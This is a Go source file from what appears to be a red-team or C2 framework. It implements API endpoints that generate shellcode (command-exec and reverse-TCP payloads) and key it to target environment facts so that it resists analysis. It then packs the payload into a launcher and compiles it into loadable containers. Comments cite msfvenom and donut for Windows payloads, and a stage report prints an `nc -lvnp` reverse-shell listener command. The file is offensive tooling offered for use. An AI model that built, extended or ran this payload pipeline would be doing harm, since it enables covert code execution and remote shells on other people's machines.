package main

// Shellcode generation API — the console side of pkg/scgen, pkg/scfit and
// pkg/scwrap.
//
// WHY THIS FILE EXISTS AT ALL. Those three packages were built, measured and
// executed on real hosts, and then were reachable only from a Go test. A
// capability nobody can invoke is indistinguishable from one that does not
// exist, and this tree already had that problem with pkg/stego. So: one info
// endpoint that hands the UI the whole truthful matrix, and one build endpoint
// that runs the chain.
//
// THE CHAIN IS THE POINT. Each stage was unit-tested in isolation long before
// anything verified that a payload survives all of them and still runs:
//
//	scgen (bytes) → shellcode.Seal (environmental keying) → packer (launcher
//	bound) → scwrap (a container the target will load)
//
// /build runs exactly that composition, in that order, and reports what each
// stage did. Any stage can be skipped by leaving its fields empty.
//
// WHAT IT REFUSES, AND WHY THAT IS A FEATURE. A darwin/arm64 payload in a
// Windows XLL used to BUILD CLEANLY and produce an artefact that could only
// crash on the target. pkg/scfit holds the platform matrix and this endpoint
// routes every container request through it, so the refusal an operator sees
// here is the same sentence the matrix gives the UI.

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"

	"internal/sync-mesh/pkg/packer"
	"internal/sync-mesh/pkg/scfit"
	"internal/sync-mesh/pkg/scgen"
	"internal/sync-mesh/pkg/scwrap"
	"internal/sync-mesh/pkg/shellcode"
)

// GET /api/scgen/info — everything the UI needs to render the builder without
// duplicating a single fact.
//
// The targets, the container matrix, the output formats and the keying facts all
// come from their own packages. A copy of any of them in the page would drift,
// and the one that drifts silently is the platform matrix — which is exactly the
// thing that must not.
func handleSCGenInfo(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")

	type formatRow struct {
		Key     string `json:"key"`
		Label   string `json:"label"`
		Fritter int    `json:"fritter"`
	}
	var formats []formatRow
	for _, f := range shellcode.Formats() {
		formats = append(formats, formatRow{f.Key, f.Label, f.Fritter})
	}

	type factRow struct {
		Key   string `json:"key"`
		Label string `json:"label"`
		Note  string `json:"note"`
	}
	var facts []factRow
	for _, f := range shellcode.Facts() {
		facts = append(facts, factRow{f.Key, f.Label, f.Note})
	}

	// The compilers scwrap needs. Reported so the UI can say "a dylib needs
	// clang and there is none" BEFORE an operator presses build, instead of
	// after.
	tools := map[string]bool{}
	for _, t := range []string{"clang", "zig"} {
		tools[t] = haveTool(t)
	}

	json.NewEncoder(w).Encode(map[string]any{
		"targets":    scgen.Targets(),
		"containers": scfit.Containers(),
		"formats":    formats,
		"facts":      facts,
		"payloads":   []string{scgen.PayloadExec},
		"tools":      tools,
		"notes": []string{
			"GENERATION IS NOT DELIVERY. These bytes run a command through the platform shell. " +
				"They are not a beacon, they do not call home, and nothing here is a C2 implant — " +
				"that is the rascal and Bandit.",
			"THE VERIFICATION TIER TRAVELS WITH THE TARGET. \"executed\" means a payload from " +
				"that target was run on a real host of that platform and its effect observed. " +
				"Anything less says so in its own words.",
			"THE CONTAINER MATRIX REFUSES CROOKED COMBINATIONS. A payload for one platform in a " +
				"container for another used to build cleanly and crash on the target; the matrix " +
				"now answers with the reason rather than a build.",
			"WINDOWS HAS NO GENERATED PAYLOAD HERE. Linux and macOS reach the kernel through " +
				"stable numbered syscalls; Windows does not, so a payload must walk the PEB and " +
				"resolve APIs by hash. That is served by driving msfvenom/donut and by Bandit's " +
				"own PIC blob, not by a stub invented here and never run.",
			"KEYING AND PACKING ARE OPTIONAL AND ORDERED. Seal first (so the ciphertext is what " +
				"gets packed), then pack, then wrap. The response reports each stage that ran.",
		},
		"restGaps": scgenAPIRestGaps(),
	})
}

func scgenAPIRestGaps() []string {
	return []string{
		"REVERSE-TCP IS darwin/arm64 ONLY. It exists and was executed there — a real listener " +
			"accepted the connection and a command ran over the socket. The Linux targets have " +
			"`exec` only: the syscall numbers differ and arm64 Linux has no dup2 at all, only " +
			"dup3, so it is a different stub rather than a renumbered one. The payload list is " +
			"per target, so this mode will not offer you a combination that has no stub.",
		"THE LISTENER ADDRESS IS IN THE PAYLOAD. reverse-tcp embeds four bytes of IPv4 and two " +
			"of port in network order. Anyone who recovers the artefact recovers the " +
			"infrastructure — keying is the answer, and it is the stage below.",
		"BAD BYTES ARE REPORTED, NOT AVOIDED. The offsets come back; nothing rewrites the " +
			"payload, because avoiding a byte needs an encoder with a decoder stub and there is " +
			"none here.",
		"A CONTAINER NEEDS A C COMPILER on this host. clang for a darwin target, zig for a linux " +
			"cross-build. When it is missing the error names which one was looked for.",
		"THE CONTAINER CARRIES THE PAYLOAD IN A PLAIN DATA SECTION unless keying or packing was " +
			"asked for. Wrapping is not hiding.",
		"THE WINDOWS CONTAINERS ARE NOT HERE. dll/xll/cpl/exe come from loader/sc, which needs " +
			"nim and mingw and takes a loaderpack-encoded artefact — that is the Shellcode tab's " +
			"pipeline, not this endpoint.",
	}
}

// scgenBuildReq is one request through the chain.
type scgenBuildReq struct {
	OS      string `json:"os"`
	Arch    string `json:"arch"`
	Payload string `json:"payload"`
	Command string `json:"command"`
	// BadBytes is a comma-separated list of hex byte values, e.g. "00,0a,20".
	BadBytes string `json:"badBytes"`

	// LHost and LPort are the listener for the reverse-tcp payload. LHost must
	// be a literal IPv4 address: pkg/scgen embeds four bytes of sockaddr_in and
	// refuses a hostname rather than resolving it, so that the operator's DNS
	// answer does not get baked into the payload without being shown.
	LHost string `json:"lhost"`
	LPort int    `json:"lport"`

	// Seal: environmental keying. Empty Kinds means no keying.
	SealKinds  []string          `json:"sealKinds"`
	SealValues map[string]string `json:"sealValues"`

	// Pack: bind to a launcher's own bytes. The launcher is uploaded base64 by
	// the operator; without it there is nothing to bind a key to.
	LauncherB64 string `json:"launcherB64"`

	// Container: a scfit id, or empty for raw bytes.
	Container string `json:"container"`

	// Format and VarName render the RAW bytes as text. Ignored when a container
	// was built, because a compiled artefact is a download.
	Format  string `json:"format"`
	VarName string `json:"varName"`
}

// POST /api/scgen/build
func handleSCGenBuild(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	var req scgenBuildReq
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		writeJSON(w, map[string]string{"error": "bad request: " + err.Error()})
		return
	}

	bad, err := parseBadBytes(req.BadBytes)
	if err != nil {
		writeJSON(w, map[string]string{"error": err.Error()})
		return
	}

	// ── stage 1: generate ──
	res, err := scgen.Generate(scgen.Spec{
		OS: req.OS, Arch: req.Arch, Payload: req.Payload,
		Command: req.Command, BadBytes: bad,
		LHost: req.LHost, LPort: req.LPort,
	})
	if err != nil {
		writeJSON(w, map[string]string{"error": err.Error()})
		return
	}
	stages := []string{fmt.Sprintf("generated %d bytes for %s/%s (%s)",
		len(res.Code), req.OS, req.Arch, res.Verified)}

	// THE LISTENER GOES IN THE STAGE REPORT, and the command to start it goes
	// with it. An artefact whose destination is not written down is one nobody
	// can attribute later — including the operator, three engagements from now.
	// And a reverse shell with no listener running is a payload that exits 1
	// and leaves only a SYN behind, which is the most common way this fails.
	if req.Payload == scgen.PayloadReverseTCP {
		stages = append(stages, fmt.Sprintf(
			"dials back to %s:%d \u2014 start the listener FIRST (`nc -lvnp %d`); "+
				"connect() is checked, so with nothing listening the payload exits 1 without "+
				"spawning a shell",
			req.LHost, req.LPort, req.LPort))
	}
	payload := res.Code
	plainLen := len(payload)

	// ── stage 2: environmental keying ──
	var sealRecipe any
	if len(req.SealKinds) > 0 {
		kinds := make([]shellcode.FactKind, 0, len(req.SealKinds))
		for _, k := range req.SealKinds {
			kinds = append(kinds, shellcode.FactKind(k))
		}
		values := map[shellcode.FactKind]string{}
		for k, v := range req.SealValues {
			values[shellcode.FactKind(k)] = v
		}
		sealed, err := shellcode.Seal(payload, kinds, values)
		if err != nil {
			writeJSON(w, map[string]string{"error": "seal: " + err.Error()})
			return
		}
		payload = sealed.Blob
		sealRecipe = sealed.Recipe
		stages = append(stages, fmt.Sprintf(
			"sealed under %d fact(s) → %d bytes (the ciphertext is what gets packed and wrapped)",
			len(kinds), len(payload)))
	}

	// ── stage 3: pack to a launcher ──
	packOffset := 0
	if strings.TrimSpace(req.LauncherB64) != "" {
		launcher, err := base64.StdEncoding.DecodeString(req.LauncherB64)
		if err != nil {
			writeJSON(w, map[string]string{"error": "launcher is not valid base64: " + err.Error()})
			return
		}
		pk, err := packer.Pack(launcher, payload, 0)
		if err != nil {
			writeJSON(w, map[string]string{"error": "pack: " + err.Error()})
			return
		}
		payload = pk.Bytes
		packOffset = pk.Offset
		stages = append(stages, fmt.Sprintf(
			"packed into a %d-byte launcher → %d bytes, payload header at offset %d "+
				"(the key is derived from the launcher's own bytes)",
			pk.LauncherLen, len(payload), pk.Offset))
	}

	sum := sha256.Sum256(payload)
	out := map[string]any{
		"ok":         true,
		"listing":    res.Listing,
		"verified":   res.Verified,
		"restGaps":   append(res.RestGaps, scgenAPIRestGaps()...),
		"badFound":   res.BadFound,
		"bytes":      len(payload),
		"plainLen":   plainLen,
		"sha256":     hex.EncodeToString(sum[:]),
		"stages":     stages,
		"packOffset": packOffset,
	}
	if sealRecipe != nil {
		out["sealRecipe"] = sealRecipe
	}

	// ── stage 4: wrap into a container, or render the raw bytes ──
	if id := strings.TrimSpace(req.Container); id != "" {
		plat := scfit.Platform{OS: req.OS, Arch: req.Arch}
		if ok, why := scfit.Fit(id, plat); !ok {
			// The matrix's own sentence, not a paraphrase.
			out["ok"] = false
			out["error"] = why
			writeJSON(w, out)
			return
		}
		dir, err := os.MkdirTemp("", "scgenapi")
		if err != nil {
			writeJSON(w, map[string]string{"error": err.Error()})
			return
		}
		defer os.RemoveAll(dir)
		wrapped, err := scwrap.Wrap(scwrap.Spec{
			Kind: scwrap.Kind(id), Platform: plat,
			Shellcode: payload, OutPath: filepath.Join(dir, "artifact"),
		})
		if err != nil {
			out["ok"] = false
			out["error"] = err.Error()
			writeJSON(w, out)
			return
		}
		blob, err := os.ReadFile(wrapped.Path)
		if err != nil {
			writeJSON(w, map[string]string{"error": "built but unreadable: " + err.Error()})
			return
		}
		csum := sha256.Sum256(blob)
		stages = append(stages, fmt.Sprintf("wrapped as %s → %d bytes (%s)",
			id, len(blob), wrapped.FileType))
		out["stages"] = stages
		out["container"] = map[string]any{
			"id":       id,
			"name":     filepath.Base(wrapped.Path),
			"size":     len(blob),
			"sha256":   hex.EncodeToString(csum[:]),
			"fileType": wrapped.FileType,
			"entry":    wrapped.Entry,
			"compiler": wrapped.Compiler,
			"source":   wrapped.Source,
			"dataB64":  base64.StdEncoding.EncodeToString(blob),
		}
		out["restGaps"] = append(out["restGaps"].([]string), wrapped.RestGaps...)
		writeJSON(w, out)
		return
	}

	format := shellcode.Format(strings.TrimSpace(req.Format))
	if format == "" {
		format = shellcode.FormatC
	}
	if format == shellcode.FormatBin {
		out["dataB64"] = base64.StdEncoding.EncodeToString(payload)
		stages = append(stages, "rendered as raw bytes (download)")
	} else {
		name := strings.TrimSpace(req.VarName)
		if name == "" {
			name = "buf"
		}
		text, err := shellcode.Render(payload, format, name)
		if err != nil {
			writeJSON(w, map[string]string{"error": "render: " + err.Error()})
			return
		}
		out["text"] = text
		stages = append(stages, "rendered as "+string(format))
	}
	out["stages"] = stages
	writeJSON(w, out)
}

// haveTool reports whether a build tool is on PATH. Reported by /info so the UI
// can say "a dylib needs clang and there is none" BEFORE the operator presses
// build, rather than after a failed compile.
func haveTool(name string) bool {
	_, err := exec.LookPath(name)
	return err == nil
}

// parseBadBytes reads "00,0a,20" or "0x00 0x0a" into byte values.
//
// Refusing a malformed entry rather than skipping it: a silently dropped bad
// byte means the report says "clean" about a delivery path that is not.
func parseBadBytes(s string) ([]byte, error) {
	s = strings.TrimSpace(s)
	if s == "" {
		return nil, nil
	}
	var out []byte
	for _, tok := range strings.FieldsFunc(s, func(r rune) bool {
		return r == ',' || r == ' ' || r == ';' || r == '\n' || r == '\t'
	}) {
		tok = strings.TrimPrefix(strings.TrimPrefix(strings.ToLower(tok), "0x"), `\x`)
		if tok == "" {
			continue
		}
		b, err := hex.DecodeString(leftPadHex(tok))
		if err != nil || len(b) != 1 {
			return nil, fmt.Errorf("badBytes: %q is not a single hex byte value", tok)
		}
		out = append(out, b[0])
	}
	return out, nil
}

func leftPadHex(s string) string {
	if len(s) == 1 {
		return "0" + s
	}
	return s
}
